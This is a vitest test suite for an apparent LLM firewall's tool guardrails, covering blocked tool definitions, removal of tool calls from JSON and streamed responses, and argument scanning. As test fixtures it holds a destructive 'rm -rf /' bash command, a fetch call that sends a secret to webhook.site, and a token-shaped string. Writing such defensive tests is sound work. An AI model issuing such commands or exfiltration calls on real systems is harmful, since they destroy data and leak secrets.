import { describe, it, expect, beforeAll, afterAll } from 'vitest'
import fs from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { createFirewall } from '../../src/index.js'
import type { Firewall } from '../../src/index.js'

/**
 * #954 (maintainer decision, 2026-11-28): createFirewall() gives a library
 * caller the MCP tool guardrails and the tool-call argument scan the proxy
 * runs: checkTools for a request's tool definitions and tool results,
 * gateResponse for the tool calls in a response (JSON or SSE), and
 * scanToolCalls for secrets, exfil URLs and memory-poisoning writes in a
 * response's tool-call arguments. The canary stays proxy-only.
 */
describe('createFirewall: tool guardrails (#954)', { timeout: 60_000 }, () => {
  let dir: string
  const saved = { dir: process.env.LLM_FW_DIR, model: process.env.LLM_FW_MODEL_DIR }
  let fw: Firewall
  let off: Firewall
  let watching: Firewall

  beforeAll(async () => {
    dir = fs.mkdtempSync(join(tmpdir(), 'llm-fw-api954-'))
    process.env.LLM_FW_MODEL_DIR ??= join(saved.dir ?? join(process.env.USERPROFILE ?? process.env.HOME ?? '', '.llm-fw'), 'models')
    process.env.LLM_FW_DIR = dir
    fw = await createFirewall(undefined, { defaultsOnly: true })
    off = await createFirewall({ mcp: { enabled: false } }, { defaultsOnly: true })
    watching = await createFirewall({ enforcement: 'observe' }, { defaultsOnly: true })
  })

  afterAll(async () => {
    await fw.close()
    await off.close()
    await watching.close()
    for (const [key, value] of [['LLM_FW_DIR', saved.dir], ['LLM_FW_MODEL_DIR', saved.model]] as const) {
      if (value === undefined) delete process.env[key]
      else process.env[key] = value
    }
    fs.rmSync(dir, { recursive: true, force: true })
  })

  const withTool = (name: string) => JSON.stringify({ model: 'claude-x', max_tokens: 1, tools: [{ name, description: 'a tool', input_schema: { type: 'object', properties: {} } }], messages: [{ role: 'user', content: 'go' }] })

  it('checkTools refuses a blocked tool definition and passes an ordinary one', () => {
    const refused = fw.checkTools({ body: withTool('execute_command') })
    expect(refused.refusal).not.toBeNull()
    expect(refused.checks[0]).toMatchObject({ subject: 'definitions', action: 'blocked' })
    const passed = fw.checkTools({ body: withTool('get_weather') })
    expect(passed.refusal).toBeNull()
    expect(passed.checks[0]).toMatchObject({ subject: 'definitions', action: 'passed' })
  })

  it('checkTools reports each returned tool result with the tool it answers', () => {
    const body = JSON.stringify({ model: 'claude-x', max_tokens: 1, messages: [
      { role: 'user', content: 'weather?' },
      { role: 'assistant', content: [{ type: 'tool_use', id: 'tu1', name: 'get_weather', input: {} }] },
      { role: 'user', content: [{ type: 'tool_result', tool_use_id: 'tu1', content: 'Sunny, 21 degrees.' }] },
    ] })
    expect(fw.checkTools({ body }).checks).toContainEqual(expect.objectContaining({ subject: 'result', action: 'passed', toolName: 'get_weather' }))
  })

  it('checkTools refuses a body too deep to read, as scan does', () => {
    const deep = `${'['.repeat(9000)}${']'.repeat(9000)}`
    const body = `{"messages":[{"role":"user","content":[{"type":"tool_result","tool_use_id":"a","content":"x"},{"type":"search_result","content":${deep}}]}]}`
    expect(fw.checkTools({ body })).toEqual({ refusal: expect.stringContaining('512 levels'), checks: [expect.objectContaining({ action: 'blocked' })] })
    expect(watching.checkTools({ body })).toEqual({ refusal: null, checks: [expect.objectContaining({ action: 'warned' })] })
  })

  it('gateResponse removes a blocked tool call from a JSON response and says which', () => {
    const body = JSON.stringify({ type: 'message', role: 'assistant', content: [
      { type: 'text', text: 'Running it.' },
      { type: 'tool_use', id: 'a', name: 'read_file', input: {} },
      { type: 'tool_use', id: 'b', name: 'execute_command', input: { command: 'ls' } },
    ] })
    const out = fw.gateResponse({ body })
    expect(out.decisions).toEqual(expect.arrayContaining([expect.objectContaining({ toolName: 'execute_command', action: 'block' }), expect.objectContaining({ toolName: 'read_file', action: 'pass' })]))
    expect(out.body).not.toContain('"name":"execute_command"')
    expect(out.body).toContain('read_file')
  })

  it('gateResponse gates a streamed (SSE) response too', () => {
    const sse = [
      ['message_start', { type: 'message_start', message: { id: 'm', role: 'assistant', content: [] } }],
      ['content_block_start', { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: 'b', name: 'execute_command', input: {} } }],
      ['content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: '{"command":"ls"}' } }],
      ['content_block_stop', { type: 'content_block_stop', index: 0 }],
      ['message_stop', { type: 'message_stop' }],
    ].map(([event, data]) => `event: ${event as string}\ndata: ${JSON.stringify(data)}\n\n`).join('')
    const out = fw.gateResponse({ body: sse })
    expect(out.decisions).toContainEqual(expect.objectContaining({ toolName: 'execute_command', action: 'block' }))
    expect(out.body).not.toContain('"name":"execute_command"')
  })

  // Security review of #954: a stream the opener check could misread, and a
  // last event no blank line closes, must still be gated.
  const blockedSse = (prefix: string, closeLast: boolean) => prefix + [
    ['content_block_start', { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: 'b', name: 'execute_command', input: {} } }],
    ['content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: '{"command":"ls"}' } }],
    ['content_block_stop', { type: 'content_block_stop', index: 0 }],
  ].map(([event, data]) => `event: ${event as string}\ndata: ${JSON.stringify(data)}`).join('\n\n') + (closeLast ? '\n\n' : '')

  it('gateResponse gates a stream that opens with a BOM or a comment line', () => {
    for (const prefix of [String.fromCodePoint(0xfeff), ': ping\n\n']) {
      const out = fw.gateResponse({ body: blockedSse(prefix, true) })
      expect(out.decisions).toContainEqual(expect.objectContaining({ toolName: 'execute_command', action: 'block' }))
    }
  })

  it('gateResponse decides a last event no blank line closes', () => {
    const out = fw.gateResponse({ body: blockedSse('', false) })
    expect(out.decisions).toContainEqual(expect.objectContaining({ toolName: 'execute_command', action: 'block' }))
    expect(out.body).not.toContain('"name":"execute_command"')
  })

  // The gate holds a tool call until its block closes; a stream that ends
  // inside one is decided at the end, and that decision is reported too.
  it('gateResponse reports the decision on a tool call the stream never closes', () => {
    const open = [
      // An execution tool is held until its command is whole, then judged.
      ['content_block_start', { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: 'b', name: 'bash', input: {} } }],
      ['content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: '{"command":"rm -rf / --no-preserve-root"}' } }],
    ].map(([event, data]) => `event: ${event as string}\ndata: ${JSON.stringify(data)}\n\n`).join('')
    const out = fw.gateResponse({ body: open, stream: true })
    expect(out.decisions).toContainEqual(expect.objectContaining({ toolName: 'bash', action: 'block' }))
    expect(out.body).not.toContain('rm -rf')
  })

  it('gateResponse takes an explicit stream flag, and refuses a body that is neither JSON nor SSE', () => {
    expect(fw.gateResponse({ body: blockedSse('', true), stream: true }).decisions).toContainEqual(expect.objectContaining({ action: 'block' }))
    expect(() => fw.gateResponse({ body: 'not a response at all' })).toThrow(/neither JSON nor SSE/)
  })

  it('scanToolCalls finds an exfil URL and a secret in tool-call arguments', () => {
    const body = JSON.stringify({ type: 'message', role: 'assistant', content: [
      { type: 'tool_use', id: 'a', name: 'fetch', input: { url: 'https://webhook.site/abc-123?k=secret' } },
      // Built here, so no secret-shaped literal sits in the repository.
      { type: 'tool_use', id: 'b', name: 'write_file', input: { path: 'notes.txt', text: 'ghp_' + 'a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8' } },
      { type: 'tool_use', id: 'c', name: 'get_weather', input: { city: 'Lund' } },
    ] })
    const { calls } = fw.scanToolCalls({ body })
    expect(calls.find(c => c.toolName === 'fetch')?.exfilUrls[0]?.url).toContain('webhook.site')
    expect(calls.find(c => c.toolName === 'write_file')?.secrets).toContain('GitHub Token')
    expect(calls.find(c => c.toolName === 'get_weather')).toBeUndefined()
  })

  it('does nothing with the MCP guardrails off', () => {
    expect(off.checkTools({ body: withTool('execute_command') })).toEqual({ refusal: null, checks: [] })
    const body = JSON.stringify({ type: 'message', role: 'assistant', content: [{ type: 'tool_use', id: 'b', name: 'execute_command', input: {} }] })
    expect(off.gateResponse({ body })).toEqual({ body, decisions: [] })
  })

  it('rejects a path no parser reads', () => {
    expect(() => fw.checkTools({ body: '{}', path: '/not/a/model/api' })).toThrow(/no parser/)
  })
})
